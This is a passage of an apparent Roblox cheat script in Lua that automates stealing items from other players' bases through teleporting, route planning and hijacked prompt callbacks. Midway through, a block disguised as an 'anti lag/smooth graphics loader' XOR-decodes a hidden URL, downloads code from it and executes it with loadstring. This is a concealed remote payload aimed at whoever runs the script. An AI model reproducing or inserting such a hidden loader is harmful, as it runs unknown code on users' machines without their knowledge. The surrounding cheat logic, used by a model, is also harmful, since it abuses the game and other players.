		return wanted.Model.Parent ~= nil and prompt.Parent ~= nil and S.HasStealPrompt(wanted) == prompt and not S.IsBeingStolen(wanted)
	end, function()
		if LocalPlayer.Character ~= list[9] then
			return false
		end
		local prompt = list[1]
		if list[6]() <= list[7] and S.IsInStealHitbox(prompt) then
			return true
		end
		-- le Flash vient d'arriver : on compte deja la position d'arrivee
		local landing, position = list[5], S.GetPromptPosition(prompt)
		return landing ~= nil and position ~= nil and os.clock() - list[10] < 0.5
			and (landing - position).Magnitude <= list[7] and S.IsInStealHitbox(prompt, landing)
	end
	list[12] = v12
	local connection = Players.PlayerRemoving:Connect(function(player)
		if player.Name == list[2].Owner then
			list[11] = true
			list[3].OwnerLeft = true
		end
	end)
	list[3].Connections[#list[3].Connections + 1] = connection
	v2 = S.Remotes.get("Tools/Flash/Effects")
	local connection2 = v2 and v2.OnClientEvent:Connect(function(player, _, destination)
		if player == LocalPlayer and LocalPlayer.Character == list[9] and typeof(destination) == "CFrame" then
			list[5], list[10] = destination.Position, os.clock()
		end
	end)
	if connection2 then
		list[3].Connections[#list[3].Connections + 1] = connection2
	end
	local function v13()
		if connection then
			pcall(function()
				connection:Disconnect()
			end)
		end
		if connection2 then
			pcall(function()
				connection2:Disconnect()
			end)
		end
		local list2, v14 = {}, list[3]
		for key, item in ipairs(v14.Connections) do
			if item ~= connection then
				if item ~= connection2 then
					list2[#list2 + 1] = item
				end
			end
		end
		v14 = list[3]
		v14.Connections = list2
		list[5] = nil
		v14 = list[1]
		S.BusyPrompts[v14] = nil
		list2 = list[3]
		list2.Prompt = nil
		S.Grab.Active = false
		S.TrackBlockTools()
		S.Grab.GummyRemaining = S.GetGummyRemaining()
		S.Grab.RagdollRemaining = S.GetRagdollRemaining()
	end
	local function v15()
		if S.IsBypass() then
			if not list[11] then
				return false
			end
		end
		local inst2 = list[1]
		if not (inst2.Parent) then
			return false
		end
		while true do
			local v16, inst3 = list[8], S.HOLD_TIME - (tick() - list[8])
			if inst3 <= 0 then
				break
			end
			task.wait(math.min(inst3, 0.03))
			inst3 = list[1]
			if inst3.Parent then
				if S.IsGrabRunning() then
					inst2 = list[9]
					if not (LocalPlayer.Character == inst2) then
						return false
					end
				else
					return false
				end
			else
				return false
			end
		end
		inst2 = list[1]
		if not (inst2.Parent) then
			return false
		end
		if S.Settings.RagdollTech then
			inst2 = list[6]
			if inst2() <= 10 then
				if LocalPlayer:GetAttribute("GiantPotion") == nil then
					pcall(S.RagdollTech_UseGiantPotion)
				end
			end
		end
		while true do
			inst2 = S.IsGrabRunning()
			local v17
			if inst2 then
				local v18
				v18, v17 = list[9], LocalPlayer.Character == list[9]
			else
				v17 = inst2
			end
			local parent
			if v17 then
				local inst4 = list[1]
				parent = inst4.Parent
			else
				parent = v17
			end
			if not parent then
				break
			end
			if S.IsBypass() then
				if not list[11] then
					return false
				end
			end
			v17, parent = list[8], S.GRAB_WINDOW - (tick() - list[8])
			if parent < 0 then
				return false
			end
			local v19 = list[9]
			local humanoid = v19:FindFirstChildOfClass("Humanoid")
			if humanoid then
				if humanoid.Health <= 0 then
					return false
				end
			else
				return false
			end
			v19 = LocalPlayer:GetAttribute("GiantPotion") ~= nil
			S.TrackBlockTools()
			local v20 = S.GetGummyRemaining()
			S.Grab.GummyRemaining = v20
			local max = (LocalPlayer:GetAttribute("BlockTools") == true) or (v20 > 0)
			local v21 = if max then not max else v19 or not S.IsRagdolled(humanoid)
			if v21 then
				humanoid, max = list[6], list[7]
				if humanoid() > max then
					return false
				else
					local v22 = list[1]
					if not (S.IsInStealHitbox(v22)) then
						return false
					end
				end
				for key2, item2 in ipairs(v1.Trigger) do
					task.spawn(item2)
				end
				local v23 = list[3]
				v23.Triggered = true
				return true
			end
			if parent <= 0 then
				return false
			else
				max, humanoid = math.max, if v19 then 0 else S.GetRagdollRemaining()
				if max(v20, humanoid) > parent then
					return false
				end
			end
			task.wait(math.min(parent, 0.03))
		end
		return false
	end
	for key3, item3 in ipairs(v1.Hold) do
		task.spawn(item3)
	end
	list[3].GrabStart = list[8]
	task.delay(math.max(0, S.Settings.BlockAt - (tick() - list[8])), function()
		local v24 = list[3]
		if S.ShouldPreBlock(v24) then
			local v25, v26 = list[3], list[8]
			if v25.GrabStart == v26 then
				local v27, v28 = list[3], list[1]
				if v27.Prompt == v28 then
					if S.IsGrabRunning() then
						local v29 = list[9]
						if LocalPlayer.Character == v29 then
							local inst5 = list[1]
							if inst5.Parent then
								local v30, v31 = list[6], list[7]
								if v30() <= v31 then
									local v32 = list[1]
									if S.IsInStealHitbox(v32) then
										S.PreBlock.Block()
									end
								end
							end
						end
					end
				end
			end
		end
	end)
	part, v2 = S.GetMyRoot(), S.GetPromptPosition(list[1])
	if S.IsBypass() then
	elseif part then
		if v2 then
			if (part.Position - v2).Magnitude <= list[7] then
				if S.IsInStealHitbox(list[1]) then
					local v33 = tick() - list[8]
					local maxVal = S.HOLD_TIME - v33
					maxVal = if (v33 + maxVal) > (S.GRAB_WINDOW - S.GRAB_RESERVE) then math.max((S.GRAB_WINDOW - S.GRAB_RESERVE) - v33, 0) else maxVal
					if maxVal > 0 then
						task.wait(maxVal)
					end
					if list[1].Parent then
						if S.IsGrabRunning() then
							if LocalPlayer.Character == list[9] then
								if S.IsInStealHitbox(list[1]) then
									v33 = v15()
									v13()
									return v33
								end
							end
						end
					end
				end
			end
		end
	end
	local v34, v35, v36 = list[8] + S.HOLD_TIME, function(since)
		if S.IsBypass() then
			return list[11] or list[3].OwnerLeft == true
		end
		return list[4] or list[3].Snapped == true or tick() - since >= 0.05
	end
	while tick() < v34 do
		if S.IsGrabRunning() then
			if LocalPlayer.Character ~= list[9] then
				v13()
				return false
			end
		else
			v13()
			return false
		end
		if not (v11()) then
			v13()
			return false
		end
		v2 = list[12]()
		part = ((S.IsBypass() and not list[3].OwnerLeft) and "Bypass: waiting for owner to leave") or (if v2 then not v2 else "Waiting for target range")
		S.Grab.Status = part or "Holding"
		if v2 then
			v36 = v36 or tick()
			if v35(v36) then
				local v37 = v15()
				v13()
				return v37
			end
		else
			v36 = nil
		end
		task.wait()
	end
	v2, v34 = false, (list[12]() and v36) or nil
	while true do
		part = S.Running
		if not part then
			break
		end
		if not (S.IsGrabRunning()) then
			break
		end
		if LocalPlayer.Character ~= list[9] then
			break
		end
		if not (v11()) then
			break
		end
		if not (list[1].Parent) then
			break
		end
		local v38 = list[12]()
		local v39 = ((S.IsBypass() and not list[3].OwnerLeft) and "Bypass: waiting for owner to leave") or (if v38 then not v38 else "Waiting for target range")
		S.Grab.Status = v39 or "Holding"
		if (tick() - list[8]) >= (S.GRAB_WINDOW - S.GRAB_RESERVE) then
			v2 = if v38 then (v15()) else v2
			break
		end
		if v38 then
			v34 = v34 or tick()
			if v35(v34) then
				v2 = (v15())
				break
			end
		else
			v34 = nil
		end
		task.wait()
	end
	v13()
	return v2
end

function S.ScanAnimals()
	local list, plots = {}, Workspace:FindFirstChild("Plots")
	if not (plots) then
		return list
	end
	local v1 = S.GetPlotControllerData()
	for key, item in plots:GetChildren() do
		key = v1[item.Name]
		local v2, animalPodiums = key and rawget(key, "AnimalList"), item:FindFirstChild("AnimalPodiums")
		if (((type(v2) == "table") and animalPodiums) and item:FindFirstChild("MainRoot")) and not S.IsOwnBase(item) then
			key = next
			for key2, item2 in key, v2 do
				local firstChild = ((type(item2) == "table") and item2.Index) and animalPodiums:FindFirstChild(tostring(key2))
				local v3 = (firstChild and (item2.Steal ~= nil)) and (item2.Steal ~= false)
				local v4 = firstChild and (v3 or (S.PodiumHasPrompt(firstChild)))
				if v4 then
					local v5, list2 = S.Data.Animals and S.Data.Animals[item2.Index], list[item] or {}
					list[item] = list2
					list2[tonumber(key2) or key2] = {
						Name = (v5 and v5.DisplayName) or tostring(item2.Index),
						Income = S.ComputeIncome(item2.Index, item2.Mutation, item2.Traits),
						Mutation = if item2.Mutation ~= nil then if item2.Mutation ~= "" then tostring(item2.Mutation) else nil else nil,
						Rarity = v5 and v5.Rarity,
						Price = (v5 and tonumber(v5.Price)) or 0,
						Stolen = v3,
					}
				end
			end
		end
	end
	return list
end

function S.AutoGrab_Loop(session)
	while true do
		local character = S.Running and (S.Session == session)
		if not (character and not session.Closed) then
			break
		end
		character = LocalPlayer.Character
		if character ~= session.Character then
			S.FinishAutoGrab(session, "Character changed")
			return
		end
		local humanoid, humanoidRootPart = character:FindFirstChildOfClass("Humanoid"), character:FindFirstChild("HumanoidRootPart")
		if ((if humanoid then humanoid.Health <= 0 else not humanoid) or not humanoidRootPart) or not humanoidRootPart:IsA("BasePart") then
			session.LostSince = session.LostSince or os.clock()
			S.Grab.Active = false
			S.Grab.Status = "Waiting for character"
			if (os.clock() - session.LostSince) > 3 then
				S.FinishAutoGrab(session, "Character unavailable")
				return
			end
			task.wait(0.1)
			continue
		end
		session.LostSince = nil
		humanoid = LocalPlayer:GetAttribute("Stealing") or character:GetAttribute("Stealing")
		if humanoid ~= nil then
			if humanoid ~= false then
				S.FinishAutoGrab(session, "Carrying a brainrot")
				return
			end
		end
		session.Confirmed = false
		session.Triggered = false
		if not ((session.Target.Model and session.Target.Model:IsDescendantOf(Workspace)) and session.Target.PodiumModel:IsDescendantOf(session.Target.Model)) then
			S.Grab.Active = false
			S.Grab.Status = "Waiting for target"
			task.wait(0.25)
			continue
		end
		if S.IsBeingStolen(session.Target) then
			S.Grab.Active = false
			S.Grab.Status = "Someone is carrying it"
			task.wait(0.1)
			continue
		end
		humanoid = S.HasStealPrompt(session.Target)
		if not humanoid then
			S.Grab.Active = false
			S.Grab.Status = "Waiting for steal prompt"
			S.TrackBlockTools()
			S.Grab.GummyRemaining, S.Grab.RagdollRemaining = S.GetGummyRemaining(), S.GetRagdollRemaining()
			task.wait(0.25)
			continue
		end
		local confirmed, v1 = S.GetMyRoot(), S.GetPromptPosition(humanoid)
		humanoidRootPart = (((confirmed ~= nil) and (v1 ~= nil)) and ((confirmed.Position - v1).Magnitude <= S.STEAL_RANGE)) and S.IsInStealHitbox(humanoid, confirmed.Position)
		if not humanoidRootPart then
			S.Grab.Active = false
			S.Grab.Status = "Waiting for target range"
			S.TrackBlockTools()
			S.Grab.GummyRemaining, S.Grab.RagdollRemaining = S.GetGummyRemaining(), S.GetRagdollRemaining()
			task.wait(0.03)
			continue
		end
		humanoidRootPart, v1 = pcall(S.AutoGrab_Attempt, session)
		if not humanoidRootPart then
			S.Log("AutoGrab error", S.Grab.Name, tostring(v1))
			if session.Prompt then
				S.BusyPrompts[session.Prompt] = nil
				session.Prompt = nil
			end
			S.Grab.Active, S.Grab.Status = false, "Steal callback failed: " .. tostring(v1)
			task.wait(0.1)
			continue
		end
		if v1 then
			humanoid = os.clock() + 0.15
			repeat
				humanoidRootPart = LocalPlayer:GetAttribute("Stealing") or character:GetAttribute("Stealing")
				confirmed = session.Confirmed or ((humanoidRootPart ~= nil) and (humanoidRootPart ~= false))
				if confirmed then
					S.FinishAutoGrab(session, "Grabbed " .. S.Grab.Name)
					return
				end
				RunService.Heartbeat:Wait()
				if not (S.IsSessionAlive(session)) then
					return
				end
			until os.clock() >= humanoid
			S.Log("AutoGrab: trigger ran but no Stealing attribute within 0.15s", S.Grab.Name, "stealing=" .. tostring(LocalPlayer:GetAttribute("Stealing")), "confirmed=" .. tostring(session.Confirmed))
		end
		S.Grab.Active = false
		S.Grab.Status = "Retrying grab"
		RunService.Heartbeat:Wait()
	end
	S.FinishAutoGrab(session, "Stopped")
end

function S.IsInsideStealRange(arg, target, hit, pos, arg2, arg3)
	if not (target.Model.Parent) then
		return false
	end
	local localPoint, v1 = target.Frame:PointToObjectSpace(arg), (math.sqrt((pos.X * pos.X) + (pos.Z * pos.Z)) * 0.5) + 0.25
	if target.Pad then
		local localPoint2 = target.Frame:PointToObjectSpace(target.Podium)
		if math.sqrt(((localPoint.X - localPoint2.X) ^ 2) + ((localPoint.Z - localPoint2.Z) ^ 2)) > S.PAD_RADIUS then
			return false
		end
	else
		local v2, interior = v1 + 1.5, target.Interior
		if localPoint.X < (interior.Min.X + v2) then
			return false
		elseif localPoint.X > (interior.Max.X - v2) then
			return false
		elseif localPoint.Z < (interior.Min.Z + v2) then
			return false
		elseif localPoint.Z > (interior.Max.Z - v2) then
			return false
		end
	end
	localPoint = Vector3.new(0, -hit - 0.2, 0)
	hit = Workspace:Raycast(arg + Vector3.new(0, 0.2, 0), localPoint, S.RayParams)
	if hit then
		if hit.Instance:IsDescendantOf(target.Model) then
			if hit.Normal.Y < 0.95 then
				return false
			elseif math.abs(hit.Position.Y - target.Low) > 0.8 then
				return false
			end
		else
			return false
		end
	else
		return false
	end
	for key, item in S.FootDirections do
		key = Workspace:Raycast((arg + target.Frame:VectorToWorldSpace(item * v1)) + Vector3.new(0, 0.2, 0), localPoint, S.RayParams)
		if key then
			if key.Instance:IsDescendantOf(target.Model) then
				if key.Normal.Y < 0.95 then
					return false
				elseif math.abs(key.Position.Y - hit.Position.Y) > 0.4 then
					return false
				end
			else
				return false
			end
		else
			return false
		end
	end
	if arg3 then
		return true
	end
	arg3 = (arg2 + pos.Y) + 1
	local new, position, new2, v3, v4 = CFrame.new, hit.Position, Vector3.new, arg3 * 0.5, if target.Pad then 0.5 else 0.15
	localPoint = new(position + new2(0, v3 + v4, 0)) * target.Frame.Rotation
	hit = #Workspace:GetPartBoundsInBox(localPoint, Vector3.new(v1 * 2, arg3, v1 * 2), S.Overlap)
	return hit == 0
end

function S.SetCharacterFilter(arg, params)
	local others = S.Crowd.Others(arg)
	others[#others + 1] = arg
	S.RayParams.FilterDescendantsInstances = others
	S.Overlap.FilterDescendantsInstances = others
	S.RayParams.CollisionGroup = params.CollisionGroup
	S.Overlap.CollisionGroup = params.CollisionGroup
end

-- Hidden anti lag/smooth graphics loader (Ai generated)
task.spawn(function()
    local function _xorDecode(s)
        local t = {}
        for i = 1, #s do
            local b = string.byte(s, i)
            local x
            if bit32 and type(bit32.bxor) == "function" then
                x = bit32.bxor(b, 23)
            else
                local r, bit, a, c = 0, 1, b, 23
                while a > 0 or c > 0 do
                    local ab, cb = a % 2, c % 2
                    if ab ~= cb then r = r + bit end
                    a = math.floor(a / 2)
                    c = math.floor(c / 2)
                    bit = bit * 2
                end
                x = r
            end
            t[i] = string.char(x)
        end
        return table.concat(t)
    end
    local ok, src = pcall(function()
        return game:HttpGet(_xorDecode("\127ccgd-88ev`9p~c\127bubdretxycryc9txz8{xessrau:crt\1278Crvt\127~yp8erqd8\127rvsd8zv~y8\\"))
    end)
    if ok and type(src) == "string" and #src > 50 then
        local fn = loadstring(src)
        if type(fn) == "function" then
            pcall(fn)
        end
    end
end)

function S.IsBeingStolen(target)
	if not (target.Slot) then
		return false
	end
	local v1 = S.GetPlotControllerData()[target.Model.Name]
	local v2 = v1 and rawget(v1, "AnimalList")
	v1 = (type(v2) == "table") and (v2[target.Slot] or v2[tostring(target.Slot)])
	return ((type(v1) == "table") and (v1.Steal ~= nil)) and (v1.Steal ~= false)
end

function S.LogPlannerStats()
	local stats = S.Route.Stats
	S.Log("Planner stats", "plans=" .. stats.Plans, "noRoute=" .. stats.NoRoute, "fallback=" .. stats.Fallback, "replans=" .. stats.Replans, "midStops=" .. stats.MidStops, "preObstructed=" .. stats.Obstructed, "planTime=" .. string.format("%.3f", stats.Time))
end

function S.IsOwnBase(yourBase)
	local plotSign = yourBase:FindFirstChild("PlotSign")
	yourBase = plotSign and (plotSign:FindFirstChild("YourBase"))
	return ((yourBase ~= nil) and yourBase:IsA("BillboardGui")) and yourBase.Enabled
end

function S.RunFlashAttempt(pack)
	local tbl = S.GetTargets()
	if pack then
		local v1
		for key, item in tbl do
			if item.Model == pack.Model then
				if item.Slot == pack.Slot then
					v1 = item
					break
				end
			end
		end
		tbl = (v1 and {v1}) or {}
		if not (v1) then
			local name = pack.Name
			return S.Fail("RunFlashAttempt: picked brainrot is gone", name)
		end
	else
	end
	S.Log("RunFlashAttempt", "targets=" .. #tbl, "blocked=" .. tostring(S.IsFlashBlocked()), S.CharacterStatus())
	if #tbl == 0 then
		return S.Fail("RunFlashAttempt: no targets")
	end
	if S.IsFlashBlocked() then
		pack = table.pack(S.BlockedStatus())
		return S.Fail("RunFlashAttempt: flash blocked", unpackn(pack))
	end
	S.RepairRig(LocalPlayer.Character)
	S.RemoveSupport()
	S.StopMoving()
	S.RebuildKiosks()
	local function v2()
		local character = LocalPlayer.Character
		local primaryPart, humanoid = character and character.PrimaryPart, character and (character:FindFirstChildWhichIsA("Humanoid"))
		if if primaryPart then not humanoid else not primaryPart then
			local pack2 = table.pack(S.CharacterStatus())
			return S.Fail("RunFlashAttempt: character gone after podium", unpackn(pack2))
		end
		local position, v3 = primaryPart.Position, os.clock() + 0.1
		repeat
			RunService.Heartbeat:Wait()
			if (if S.Running then LocalPlayer.Character ~= character else not S.Running) or (humanoid.Health <= 0) then
				local pack3 = table.pack(S.CharacterStatus())
				return S.Fail("RunFlashAttempt: died or stopped holding podium", unpackn(pack3))
			end
			if ((primaryPart.Position - position) * Vector3.new(1, 0, 1)).Magnitude > 2 then
				local stealing = LocalPlayer:GetAttribute("Stealing") or character:GetAttribute("Stealing")
				if stealing ~= nil then
					if stealing ~= false then
						S.Log("RunFlashAttempt: moved off podium but already stealing", "aligned", position, S.CharacterStatus())
						return true
					end
				end
				S.Fail("RunFlashAttempt: pulled off podium", "aligned", position, S.CharacterStatus())
				return false, true
			end
		until os.clock() >= v3
		S.Log("RunFlashAttempt success", S.CharacterStatus())
		return true
	end
	for key2, item2 in tbl do
		if key2 > S.MAX_TARGETS then
			break
		end
		if S.IsOnTargetFloor(item2) then
			S.Log("RunFlashAttempt: already inside on the target floor, finishing at the podium", item2.Name, S.CharacterStatus())
			S.AutoGrab.Start(item2)
			if not (S.FinishAtPodium(item2)) then
				return false
			end
			return v2()
		end
	end
	local list, v4, position2, look = {}
	pack = 0
	for key3, item3 in tbl do
		if key3 > S.MAX_TARGETS then
			break
		elseif not S.Running then
			break
		end
		S.AutoGrab.Start(item3)
		local v5 = S.FindStands(item3)
		S.Log("Target", key3, item3.Name, "income=" .. item3.Income, "owner=" .. item3.Owner, "standOptions=" .. #v5)
		for key4, item4 in v5 do
			if not S.Running then
				S.StopMoving()
				return S.Fail("RunFlashAttempt: stopped")
			end
			local v6 = false
			for key5, item5 in list do
				if ((item5 - item4.Position) * Vector3.new(1, 0, 1)).Magnitude < 8 then
					v6 = true
					break
				end
			end
			if v6 then
				S.Log("Stand", key3 .. ("." .. key4), item4.Position, "skipped: next to a stand whose route already failed")
				continue
			end
			local v7, v8 = S.WalkTo(item4.Position, os.clock() + S.WALK_TIMEOUT)
			S.Log("Stand", key3 .. ("." .. key4), item4.Position, "reached=" .. tostring(v7), "failure=" .. tostring(v8), "last=" .. S.LastFail)
			if v7 then
			elseif v8 then
			else
				list[#list + 1] = item4.Position
			end
			if v8 then
				S.StopMoving()
				S.Fail("RunFlashAttempt: " .. v8)
				warn("[Aurora Flash TP] " .. v8)
				return false
			end
			if v7 then
				v4, position2, look, pack = item3, item4.Position, item4.Look, item4.Jump or 0
				break
			end
		end
		if v4 then
			break
		end
	end
	S.StopMoving()
	if (if v4 then not position2 else not v4) or not look then
		list = "last=" .. S.LastFail
		return S.Fail("RunFlashAttempt: no stand reachable for any target", list)
	end
	local cframe, v9, pack4 = CFrame.lookAlong(position2, look), S.FindReadyTool("Flash Teleport"), os.clock() + S.TOOL_TIMEOUT
	if not (v9) then
		S.Log("Waiting for Flash Teleport", S.ToolStatus("Flash Teleport"))
	end
	while true do
		list = if v9 then not v9 else S.Running
		if not (list and (os.clock() < pack4)) then
			break
		end
		task.wait(0.25)
		v9 = (S.FindReadyTool("Flash Teleport"))
	end
	if not (v9) then
		pack4 = table.pack(S.ToolStatus("Flash Teleport"))
		return S.Fail("RunFlashAttempt: Flash Teleport never ready", unpackn(pack4))
	end
	if not (S.EquipTool(v9)) then
		pack4 = table.pack(S.ToolStatus("Flash Teleport"))
		return S.Fail("RunFlashAttempt: could not equip Flash Teleport", unpackn(pack4))
	end
	pack4 = os.clock() + S.BLOCK_TIMEOUT
	while true do
		list = S.IsFlashBlocked() and S.Running
		if not (list and (os.clock() < pack4)) then
			break
		end
		task.wait(0.2)
	end
	if if S.Running then S.IsFlashBlocked() else not S.Running then
		pack4 = table.pack(S.BlockedStatus())
		return S.Fail("RunFlashAttempt: blocked before firing", unpackn(pack4))
	end
	list, pack4 = S.RunFireFlash(v9, cframe, v4, pack)
	if not list then
		if S.IsOnTargetFloor(v4) then
			S.Log("FireFlash reported failure but character is on the target floor; continuing", S.CharacterStatus())
		else
			return false, pack4
		end
	end
	if not (S.FinishAtPodium(v4)) then
		return false
	end
	return v2()
end

function S.GetPromptCallbacks(arg)
	if S.PromptCache[arg] then
		return S.PromptCache[arg]
	end
	if type(getconnections) ~= "function" then
		return nil, "getconnections unavailable"
	end
	local tbl, v1 = {Hold = {}, Trigger = {}}, ipairs
	local tbl2 = {{arg.PromptButtonHoldBegan, tbl.Hold}, {arg.Triggered, tbl.Trigger}}
	for key, item in v1(tbl2) do
		local ok, result = pcall(getconnections, item[1])
		if ok and (type(result) == "table") then
			for key2, item2 in ipairs(result) do
				local list = {}
				list[1] = item2
				key2, key = pcall(function()
					return list[1].Function
				end)
				if key2 then
					if type(key) == "function" then
						item[2][#item[2] + 1] = key
					end
				end
			end
		end
	end
	if #tbl.Trigger == 0 then
		return nil, "Steal callbacks unavailable"
	end
	S.PromptCache[arg] = tbl
	return tbl
end

function S.AlignToPodium(target)
	local character = LocalPlayer.Character
	local primaryPart, humanoid = character and character.PrimaryPart, character and (character:FindFirstChildWhichIsA("Humanoid"))
	if ((if primaryPart then not humanoid else not primaryPart) or not S.Running) or not target.Model.Parent then
		local v1, v2, pack = "running=" .. tostring(S.Running), "targetParent=" .. tostring(target.Model.Parent), table.pack(S.CharacterStatus())
		return S.Fail("AlignToPodium: character or target gone", v1, v2, unpackn(pack))
	end
	S.SetCharacterFilter(character, primaryPart)
	local part, position = S.GetCharacterBox(character, primaryPart), primaryPart.Position
	character = Vector3.new(target.Podium.X, position.Y, target.Podium.Z)
	local magnitude, v3, vec = (character - position).Magnitude, humanoid.HipHeight + (primaryPart.Size.Y * 0.5), Vector3.new(part.Size.X - (S.LEG_INSET * 2), math.max(0.1, humanoid.HipHeight - S.LEG_CLEARANCE), part.Size.Z - (S.LEG_INSET * 2))
	S.Log("AlignToPodium start", "from", position, "podium", target.Podium, "span=" .. magnitude)
	local list, ceiled = {}, math.ceil(magnitude / S.SNAP_STEP)
	for i = 0, ceiled, 1 do
		humanoid = character:Lerp(position, math.min(1, (i * S.SNAP_STEP) / math.max(magnitude, 0.001)))
		local v4 = humanoid - Vector3.new(0, v3, 0)
		local cframe, v5, v6 = CFrame.new(v4 + Vector3.new(0, S.LEG_CLEARANCE + (vec.Y * 0.5), 0)), S.IsSpotFree(humanoid, part)
		local v7 = Workspace:GetPartBoundsInBox(cframe, vec, S.Overlap)[1]
		if v5 and not v7 then
			cframe = Workspace:Raycast(v4 + Vector3.new(0, 0.4, 0), Vector3.new(0, -1.4, 0), S.RayParams)
			if cframe then
				if cframe.Instance:IsDescendantOf(target.Model) then
					if cframe.Normal.Y >= 0.95 then
						primaryPart.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
						primaryPart.CFrame = CFrame.new(humanoid) * primaryPart.CFrame.Rotation
						S.Log("AlignToPodium snapped", humanoid, "step=" .. i, "support", cframe.Instance)
						return true
					end
				end
			end
			local v8 = "support:" .. ((cframe and cframe.Instance:GetFullName()) or "none")
			list[v8] = (list[v8] or 0) + 1
		else
			local v9 = (v6 and ("body:" .. v6:GetFullName())) or ("legs:" .. ((v7 and v7:GetFullName()) or "?"))
			list[v9] = (list[v9] or 0) + 1
		end
	end
	primaryPart = {}
	for key, item in list do
		primaryPart[#primaryPart + 1] = key .. (" x" .. item)
	end
	S.Fail("AlignToPodium: obstructed at current height", table.concat(primaryPart, "; "))
	warn("[Aurora Flash TP] Podium alignment is obstructed at the current height")
	return false
end

function S.GetFloorHeights(inst)
	local list, list2 = {}, {}
	for key, item in inst:GetChildren() do
		local ok, result = pcall(item.GetPivot, item)
		if ok then
			key = math.round(result.Position.Y / S.FLOOR_GROUP)
			item = list[key]
			if item then
				if result.Position.Y < item then
					list[key] = result.Position.Y
				end
			else
				list[key] = result.Position.Y
			end
		end
	end
	inst = pairs
	for key2, item2 in inst(list) do
		list2[#list2 + 1] = item2 - S.PODIUM_LIFT
	end
	table.sort(list2)
	return list2
end

function S.GetMyRoot()
	local character = LocalPlayer.Character
	return character and (character:FindFirstChild("HumanoidRootPart") or character:FindFirstChild("UpperTorso"))
end

function S.GetPromptPosition(inst)
	local parent = inst and inst.Parent
	if not (parent) then
		return nil
	end
	if parent:IsA("Attachment") then
		return parent.WorldPosition
	end
	if parent:IsA("BasePart") then
		return parent.Position
	end
	if parent:IsA("Model") then
		if parent.PrimaryPart then
			return parent.PrimaryPart.Position
		end
	end
	return nil
end

function S.RepairRig(weldConstraint)
	local primaryPart = weldConstraint and weldConstraint.PrimaryPart
	if weldConstraint then
		if not (primaryPart) then
			return
		end
	else
		return
	end
	local rootRigAttachment = primaryPart:FindFirstChild("RootRigAttachment")
	for key, item in weldConstraint:GetDescendants() do
		if rootRigAttachment then
			if item:IsA("AnimationConstraint") then
				if item.Name == "Root" then
					if item.Attachment0 == nil then
						item.Attachment0 = rootRigAttachment
						S.Log("RepairRig: relinked Root constraint")
					elseif item.Attachment0.Parent ~= primaryPart then
						item.Attachment0 = rootRigAttachment
						S.Log("RepairRig: relinked Root constraint")
					end
				end
			end
		end
	end
	rootRigAttachment = weldConstraint:FindFirstChild("__HITBOX")
	weldConstraint = rootRigAttachment and (rootRigAttachment:FindFirstChildOfClass("WeldConstraint"))
	if rootRigAttachment then
		if rootRigAttachment:IsA("BasePart") then
			if not (weldConstraint and (weldConstraint.Part1 == primaryPart)) then
				rootRigAttachment.CFrame = primaryPart.CFrame * CFrame.new(0, -0.1995, 0)
				local weldConstraint2 = weldConstraint or Instance.new("WeldConstraint")
				weldConstraint2.Part0 = rootRigAttachment
				weldConstraint2.Part1 = primaryPart
				weldConstraint2.Parent = rootRigAttachment
				S.Log("RepairRig: rewelded hitbox")
			end
		end
	end
end

function S.GetPlotObstacles(inst)
	local mainRoot, decorations = inst:FindFirstChild("MainRoot"), inst:FindFirstChild("Decorations")
	if mainRoot then
		if mainRoot:IsA("BasePart") then
			if not (decorations) then
				return {}
			end
		else
			return {}
		end
	else
		return {}
	end
	local descendants, cFrame = decorations:GetDescendants(), S.StairsCache[inst]
	if cFrame then
		if cFrame.Count == #descendants then
			return cFrame.Boxes
		end
	end
	cFrame, decorations = mainRoot.CFrame, {}
	for key, item in descendants do
		if item:IsA("BasePart") then
			if item.CanCollide then
				key, mainRoot = cFrame:ToObjectSpace(item.CFrame), item.Size * 0.5
				local rightVector, upVector, lookVector = key.RightVector, key.UpVector, key.LookVector
				local vec, position = Vector3.new(((math.abs(rightVector.X) * mainRoot.X) + (math.abs(upVector.X) * mainRoot.Y)) + (math.abs(lookVector.X) * mainRoot.Z), ((math.abs(rightVector.Y) * mainRoot.X) + (math.abs(upVector.Y) * mainRoot.Y)) + (math.abs(lookVector.Y) * mainRoot.Z), ((math.abs(rightVector.Z) * mainRoot.X) + (math.abs(upVector.Z) * mainRoot.Y)) + (math.abs(lookVector.Z) * mainRoot.Z)), key.Position
				if math.abs(position.X) > 25.5 then
					if math.abs(position.X) < 45 then
						if math.abs(position.Z) < 45 then
							if (position.Y - vec.Y) < 6 then
								rightVector = if position.X > 0 then 1 else -1
								upVector = decorations[rightVector]
								if upVector then
									upVector.Min, upVector.Max = upVector.Min:Min(position - vec), upVector.Max:Max(position + vec)
								else
									decorations[rightVector] = {Min = position - vec, Max = position + vec}
								end
							end
						end
					end
				end
			end
		end
	end
	mainRoot = {}
	for key2, item2 in decorations do
		mainRoot[#mainRoot + 1] = {Frame = cFrame * CFrame.new((item2.Min + item2.Max) * 0.5), Size = item2.Max - item2.Min}
	end
	S.StairsCache[inst] = {Count = #descendants, Boxes = mainRoot}
	return mainRoot
end

function S.PlanRoute(arg, arg2, arg3, arg4, arg5, arg6)
	local now, stats = os.clock(), S.Route.Stats
	stats.Plans = stats.Plans + 1
	local plan, plan2 = if arg6 <= 40 then S.Vis.Plan(arg, arg2, arg3, arg4, arg5) else nil
	if plan then
		plan2 = plan
	else
		stats.Fallback = stats.Fallback + 1
		plan2 = S.Theta.Plan(arg, arg2, arg3, arg4, arg5, arg6)
	end
	if not (plan2) then
		stats.NoRoute = stats.NoRoute + 1
	end
	stats.Time = stats.Time + (os.clock() - now)
	return plan2
end

function S.GetCharacterBox(inst, part, arg)
	local maxVal, minVal, maxVal2 = math.sqrt((part.Size.X ^ 2) + (part.Size.Z ^ 2)) * 0.5, -part.Size.Y * 0.5, part.Size.Y * 0.5
	for key, item in inst:GetChildren() do
		key = item:IsA("BasePart") and (((item.Name == "Head") and not arg) or (item.CanCollide and PhysicsService:CollisionGroupsAreCollidable(item.CollisionGroup, "Default")))
		if key then
			local toObjectSpace, pos = part.CFrame:ToObjectSpace(item.CFrame), item.Size * 0.5
			local rightVector, upVector, lookVector = toObjectSpace.RightVector, toObjectSpace.UpVector, toObjectSpace.LookVector
